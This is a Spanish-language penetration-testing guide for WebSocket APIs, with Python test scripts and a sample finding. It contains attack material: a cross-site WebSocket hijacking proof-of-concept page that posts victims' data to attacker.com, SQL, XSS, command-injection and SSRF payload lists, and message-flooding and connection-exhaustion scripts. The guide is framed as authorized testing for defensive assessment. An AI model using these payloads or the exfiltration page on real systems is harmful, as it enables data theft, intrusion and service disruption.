---
name: pruebas-de-seguridad-en-api-websocket
description: Evalúa implementaciones de API WebSocket en busca de falta de autenticación
  en el apretón de manos de actualización, secuestro de WebSocket entre sitios (CSWSH),
  inyección de mensajes, validación insuficiente de entradas, denegación de servicio
  por inundación de mensajes y fuga de información, usando la intercepción de WebSocket
  de Burp Suite y la CLI wscat para crear cargas útiles maliciosas. Úselo en pruebas
  de penetración de API en tiempo real o evaluaciones de CSWSH/omisión de autorización
  en canales WebSocket.
domain: cybersecurity
subdomain: api-security
tags:
- seguridad-de-api
- websocket
- cswsh
- tiempo-real
- inyeccion
- autenticacion
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1552.001
- T1055
- T1059
---
# Pruebas de seguridad en API WebSocket

## Cuándo utilizar

- Al evaluar APIs de comunicación en tiempo real que usan protocolos WebSocket (`ws://`) o Secure WebSocket (`wss://`)
- Al probar secuestro de WebSocket entre sitios (CSWSH), donde la página de un atacante se conecta a un servidor WebSocket legítimo
- Al evaluar la aplicación de autenticación y autorización en conexiones y mensajes WebSocket
- Al probar la validación de entrada en cargas útiles de mensajes WebSocket en busca de vulnerabilidades de inyección
- Al evaluar implementaciones de WebSocket frente a denegación de servicio mediante inundación de mensajes o tramas de gran tamaño

**No utilizar** sin autorización por escrito. Las pruebas de WebSocket pueden interrumpir servicios en tiempo real y afectar a otros usuarios conectados.

## Requisitos previos

- Autorización por escrito especificando el endpoint WebSocket y el alcance de las pruebas
- Burp Suite Professional con capacidad de intercepción de WebSocket
- Python 3.10+ con las bibliotecas `websockets` y `asyncio`
- Herramientas de desarrollo del navegador para observar apretones de manos y tramas WebSocket
- Herramienta CLI wscat para interacción manual con WebSocket: `npm install -g wscat`
- Conocimiento del subprotocolo WebSocket en uso (JSON-RPC, STOMP, personalizado)

## Flujo de trabajo

### Paso 1: Descubrimiento de endpoints WebSocket y análisis del apretón de manos

```python
import asyncio
import websockets
import json
import ssl
import time

WS_URL = "wss://target-api.example.com/ws"
AUTH_TOKEN = "Bearer <token>"

# Capture and analyze the WebSocket handshake
async def analyze_handshake():
    """Analyze WebSocket upgrade request and response headers."""
    try:
        async with websockets.connect(
            WS_URL,
            extra_headers={"Authorization": AUTH_TOKEN},
            ssl=ssl.create_default_context()
        ) as ws:
            print(f"Connected to: {WS_URL}")
            print(f"Protocol: {ws.subprotocol}")
            print(f"Extensions: {ws.extensions}")

            # Send a test message
            test_msg = json.dumps({"type": "ping"})
            await ws.send(test_msg)
            response = await asyncio.wait_for(ws.recv(), timeout=5)
            print(f"Server response: {response}")

            return True
    except websockets.exceptions.InvalidStatusCode as e:
        print(f"Connection rejected: {e.status_code}")
        return False
    except Exception as e:
        print(f"Connection error: {e}")
        return False

asyncio.run(analyze_handshake())
```

### Paso 2: Pruebas de autenticación y autorización

```python
async def test_ws_authentication():
    """Test if WebSocket requires authentication."""
    results = []

    # Test 1: Connect without any authentication
    try:
        async with websockets.connect(WS_URL) as ws:
            await ws.send(json.dumps({"type": "get_user_data"}))
            resp = await asyncio.wait_for(ws.recv(), timeout=5)
            results.append({
                "test": "No authentication",
                "status": "VULNERABLE",
                "response": resp[:200]
            })
            print(f"[VULN] WebSocket accessible without authentication")
    except websockets.exceptions.InvalidStatusCode:
        results.append({"test": "No authentication", "status": "SECURE"})
    except Exception as e:
        results.append({"test": "No authentication", "status": f"ERROR: {e}"})

    # Test 2: Connect with invalid token
    try:
        async with websockets.connect(WS_URL,
            extra_headers={"Authorization": "Bearer invalid_token"}) as ws:
            await ws.send(json.dumps({"type": "get_user_data"}))
            resp = await asyncio.wait_for(ws.recv(), timeout=5)
            results.append({
                "test": "Invalid token",
                "status": "VULNERABLE",
                "response": resp[:200]
            })
    except websockets.exceptions.InvalidStatusCode:
        results.append({"test": "Invalid token", "status": "SECURE"})
    except Exception as e:
        results.append({"test": "Invalid token", "status": f"ERROR: {e}"})

    # Test 3: Connect with expired token
    expired_token = "Bearer eyJhbGciOiJIUzI1NiJ9.eyJleHAiOjE2MDAwMDAwMDB9.expired"
    try:
        async with websockets.connect(WS_URL,
            extra_headers={"Authorization": expired_token}) as ws:
            await ws.send(json.dumps({"type": "get_user_data"}))
            resp = await asyncio.wait_for(ws.recv(), timeout=5)
            results.append({"test": "Expired token", "status": "VULNERABLE"})
    except (websockets.exceptions.InvalidStatusCode, Exception):
        results.append({"test": "Expired token", "status": "SECURE"})

    # Test 4: Token in query parameter (leakage risk)
    try:
        async with websockets.connect(f"{WS_URL}?token={AUTH_TOKEN}") as ws:
            await ws.send(json.dumps({"type": "ping"}))
            resp = await asyncio.wait_for(ws.recv(), timeout=5)
            results.append({
                "test": "Token in URL",
                "status": "INFO - Token accepted in query parameter (may leak in logs)"
            })
    except Exception:
        results.append({"test": "Token in URL", "status": "REJECTED"})

    for r in results:
        print(f"  [{r['status'][:10]}] {r['test']}")

    return results

asyncio.run(test_ws_authentication())
```

### Paso 3: Pruebas de secuestro de WebSocket entre sitios (CSWSH)

```python
async def test_cswsh():
    """Test for Cross-Site WebSocket Hijacking vulnerability."""
    # CSWSH occurs when the WebSocket server does not validate the Origin header
    # An attacker's website can connect to the legitimate WebSocket and steal data

    origins_to_test = [
        None,                                    # No Origin header
        "https://evil.com",                      # Attacker domain
        "https://target-api.example.com.evil.com",  # Subdomain confusion
        "null",                                  # Null origin (sandboxed iframe)
        "https://target-api.example.com",        # Legitimate origin
        "http://target-api.example.com",         # HTTP downgrade
    ]

    print("=== CSWSH Testing ===\n")
    for origin in origins_to_test:
        try:
            headers = {"Authorization": AUTH_TOKEN}
            if origin:
                headers["Origin"] = origin

            async with websockets.connect(WS_URL, extra_headers=headers) as ws:
                # Try to receive data that should be restricted
                await ws.send(json.dumps({"type": "get_messages"}))
                resp = await asyncio.wait_for(ws.recv(), timeout=5)

                if origin and origin != "https://target-api.example.com":
                    print(f"[CSWSH] Origin '{origin}' -> ACCEPTED (data received)")
                else:
                    print(f"[OK] Origin '{origin}' -> Accepted (legitimate)")
        except websockets.exceptions.InvalidStatusCode as e:
            print(f"[BLOCKED] Origin '{origin}' -> Rejected ({e.status_code})")
        except Exception as e:
            print(f"[ERROR] Origin '{origin}' -> {e}")

asyncio.run(test_cswsh())

# PoC HTML page for CSWSH exploitation
CSWSH_POC = """
<!DOCTYPE html>
<html>
<head><title>CSWSH PoC</title></head>
<body>
<script>
// This page, hosted on attacker.com, connects to the target WebSocket
// If the server doesn't validate Origin, the victim's browser will
// send cookies/credentials and the attacker receives the data

var ws = new WebSocket("wss://target-api.example.com/ws");

ws.onopen = function() {
    console.log("Connected to target WebSocket");
    ws.send(JSON.stringify({type: "get_messages"}));
    ws.send(JSON.stringify({type: "get_user_data"}));
};

ws.onmessage = function(event) {
    console.log("Stolen data:", event.data);
    // Exfiltrate to attacker server
    fetch("https://attacker.com/collect", {
        method: "POST",
        body: event.data
    });
};
</script>
<p>Loading... (CSWSH attack in progress)</p>
</body>
</html>
"""
```

### Paso 4: Pruebas de inyección de mensajes WebSocket

```python
async def test_ws_injection():
    """Test WebSocket messages for injection vulnerabilities."""

    INJECTION_PAYLOADS = {
        "sql": [
            {"type": "search", "query": "' OR '1'='1"},
            {"type": "search", "query": "'; DROP TABLE messages;--"},
            {"type": "get_message", "id": "1 UNION SELECT username,password FROM users--"},
        ],
        "nosql": [
            {"type": "search", "query": {"$ne": ""}},
            {"type": "get_user", "filter": {"$gt": ""}},
        ],
        "xss": [
            {"type": "send_message", "content": "<script>alert('xss')</script>"},
            {"type": "send_message", "content": "<img src=x onerror=alert(1)>"},
            {"type": "update_name", "name": "Test<script>document.location='https://evil.com'</script>"},
        ],
        "command": [
            {"type": "process", "file": "test; cat /etc/passwd"},
            {"type": "convert", "input": "test | id"},
        ],
        "ssrf": [
            {"type": "load_url", "url": "http://169.254.169.254/latest/meta-data/"},
            {"type": "webhook", "callback": "http://localhost:6379/"},
        ],
        "overflow": [
            {"type": "send_message", "content": "A" * 100000},
            {"type": "search", "query": "B" * 1000000},
        ],
    }

    async with websockets.connect(WS_URL,
        extra_headers={"Authorization": AUTH_TOKEN}) as ws:

        for category, payloads in INJECTION_PAYLOADS.items():
            for payload in payloads:
                try:
                    await ws.send(json.dumps(payload))
                    resp = await asyncio.wait_for(ws.recv(), timeout=5)

                    # Analyze response for injection indicators
                    resp_lower = resp.lower()
                    indicators = []
                    if any(kw in resp_lower for kw in ["sql", "syntax", "mysql", "postgresql"]):
                        indicators.append("SQL error")
                    if any(kw in resp_lower for kw in ["root:", "uid=", "etc/passwd"]):
                        indicators.append("Command output")
                    if any(kw in resp_lower for kw in ["ami-id", "instance-id", "metadata"]):
                        indicators.append("SSRF data")
                    if "script" in resp_lower and "xss" not in category:
                        indicators.append("Reflected XSS")

                    if indicators:
                        print(f"[{category.upper()}] {json.dumps(payload)[:60]} -> {indicators}")
                    elif len(resp) > 10000:
                        print(f"[OVERFLOW] Large response: {len(resp)} bytes")
                except asyncio.TimeoutError:
                    pass
                except websockets.exceptions.ConnectionClosed:
                    print(f"[CRASH] Connection closed after {category} payload")
                    # Reconnect
                    break

asyncio.run(test_ws_injection())
```

### Paso 5: Pruebas de denegación de servicio

```python
async def test_ws_dos():
    """Test WebSocket for DoS vulnerabilities."""
    print("=== WebSocket DoS Testing ===\n")

    # Test 1: Message flooding
    async def flood_test():
        async with websockets.connect(WS_URL,
            extra_headers={"Authorization": AUTH_TOKEN}) as ws:
            count = 0
            start = time.time()
            for i in range(10000):
                try:
                    await ws.send(json.dumps({"type": "ping", "id": i}))
                    count += 1
                except websockets.exceptions.ConnectionClosed:
                    break
            elapsed = time.time() - start
            print(f"  Flood test: {count} messages in {elapsed:.1f}s ({count/elapsed:.0f} msg/s)")

    await flood_test()

    # Test 2: Large message
    async def large_message_test():
        sizes = [1024, 10240, 102400, 1024000, 10240000]  # 1KB to 10MB
        async with websockets.connect(WS_URL,
            extra_headers={"Authorization": AUTH_TOKEN},
            max_size=20*1024*1024) as ws:
            for size in sizes:
                try:
                    large_msg = json.dumps({"type": "data", "payload": "A" * size})
                    await ws.send(large_msg)
                    resp = await asyncio.wait_for(ws.recv(), timeout=5)
                    print(f"  Large message ({size} bytes): Accepted")
                except (websockets.exceptions.ConnectionClosed, asyncio.TimeoutError) as e:
                    print(f"  Large message ({size} bytes): Rejected/Disconnected")
                    break

    await large_message_test()

    # Test 3: Connection exhaustion
    async def connection_exhaustion():
        connections = []
        for i in range(100):
            try:
                ws = await websockets.connect(WS_URL,
                    extra_headers={"Authorization": AUTH_TOKEN})
                connections.append(ws)
            except Exception:
                break
        print(f"  Connection exhaustion: {len(connections)} concurrent connections established")
        for ws in connections:
            await ws.close()

    await connection_exhaustion()

asyncio.run(test_ws_dos())
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **WebSocket** | Protocolo de comunicación bidireccional completa sobre una única conexión TCP, establecido mediante un apretón de manos de actualización HTTP |
| **CSWSH** | Cross-Site WebSocket Hijacking — ataque en el que un sitio web malicioso inicia una conexión WebSocket a un servidor legítimo usando las credenciales del navegador de la víctima |
| **Validación de Origin** | Comprobación del encabezado Origin en el servidor durante el apretón de manos WebSocket para evitar CSWSH rechazando conexiones desde dominios no autorizados |
| **Trama WebSocket** | Unidad básica de datos en la comunicación WebSocket, que contiene código de operación, enmascaramiento, longitud de carga útil y datos |
| **Apretón de manos de actualización** | Solicitud HTTP con encabezados `Upgrade: websocket` y `Connection: Upgrade` que establece la conexión WebSocket |
| **Inundación de mensajes** | Envío de un gran volumen de mensajes WebSocket para agotar los recursos del servidor (memoria, CPU, ancho de banda) |

## Herramientas y sistemas

- **Burp Suite Professional**: Intercepta apretones de manos y mensajes WebSocket, permitiendo modificación y repetición
- **OWASP ZAP**: Pruebas de WebSocket con fuzzing de mensajes, intercepción y puntos de interrupción
- **wscat**: Cliente WebSocket de línea de comandos para pruebas manuales: `wscat -c wss://target.com/ws -H "Authorization: Bearer token"`
- **websocat**: Herramienta CLI avanzada de WebSocket con capacidades de proxy, difusión y scripting
- **Autobahn TestSuite**: Marco integral de pruebas de cumplimiento y seguridad del protocolo WebSocket

## Escenarios comunes

### Escenario: Evaluación de seguridad WebSocket en una aplicación de chat

**Contexto**: Una aplicación de mensajería utiliza WebSocket para chat en tiempo real. El endpoint gestiona la entrega de mensajes, indicadores de escritura, confirmaciones de lectura y presencia de usuarios. La autenticación se basa en cookies.

**Enfoque**:
1. Analizar el apretón de manos WebSocket: conexión establecida en `wss://chat.example.com/ws` con autenticación por cookie de sesión
2. Probar CSWSH: el servidor WebSocket no valida el encabezado Origin; la página de un atacante puede conectarse y recibir los mensajes de la víctima
3. Probar autenticación: el WebSocket acepta conexiones con cookies de sesión caducadas (validación solo en el apretón de manos, no en mensajes posteriores)
4. Probar autorización: el Usuario A puede enviar mensajes a canales privados de los que no es miembro manipulando el ID del canal
5. Probar inyección: el contenido del mensaje se almacena sin sanitizar; la carga útil XSS se ejecuta en los navegadores de otros usuarios
6. Probar inundación de mensajes: el servidor acepta 5000 mensajes por segundo sin límite de tasa, provocando picos de CPU
7. Detectar que los mensajes WebSocket incluyen el ID interno, el correo y la IP del remitente (fuga de información)

**Errores comunes**:
- No probar CSWSH porque la aplicación usa autenticación por tokens (las cookies se envían automáticamente con WebSocket)
- Probar solo la autenticación del apretón de manos inicial sin verificar la autorización continua por mensaje
- Pasar por alto vulnerabilidades de inyección porque las cargas útiles van en tramas JSON de WebSocket en lugar de parámetros HTTP
- No probar el comportamiento de reconexión (¿el servidor vuelve a validar la autenticación al reconectarse?)
- Ignorar que las conexiones WebSocket pueden omitir los límites de tasa HTTP y las reglas del WAF

## Formato de salida

```
## Finding: Cross-Site WebSocket Hijacking Enables Real-Time Data Theft

**ID**: API-WS-001
 **Severity**: High (CVSS 8.1)
**Affected Endpoint**: wss://chat.example.com/ws

**Description**:
The WebSocket server does not validate the Origin header during the
handshake. An attacker can host a malicious web page that opens a
WebSocket connection to the chat server using the victim's session
cookie. All messages, typing indicators, and presence data are
forwarded to the attacker in real time.

**Proof of Concept**:
Host the CSWSH PoC page on attacker.com. When a logged-in user
visits the page, the JavaScript establishes a WebSocket connection
to the chat server. The server authenticates the connection using
the victim's cookie and delivers all real-time chat data to the
attacker's connection.

**Impact**:
Real-time interception of all private messages, presence data,
and typing indicators for any user who visits the attacker's page.

**Remediation**:
1. Validate the Origin header against an allowlist of legitimate domains
2. Implement CSRF tokens in the WebSocket handshake URL
3. Use token-based authentication (Authorization header) instead of cookies for WebSocket
4. Implement per-message authorization checks, not just connection-level authentication
5. Add rate limiting on WebSocket message volume per connection
```
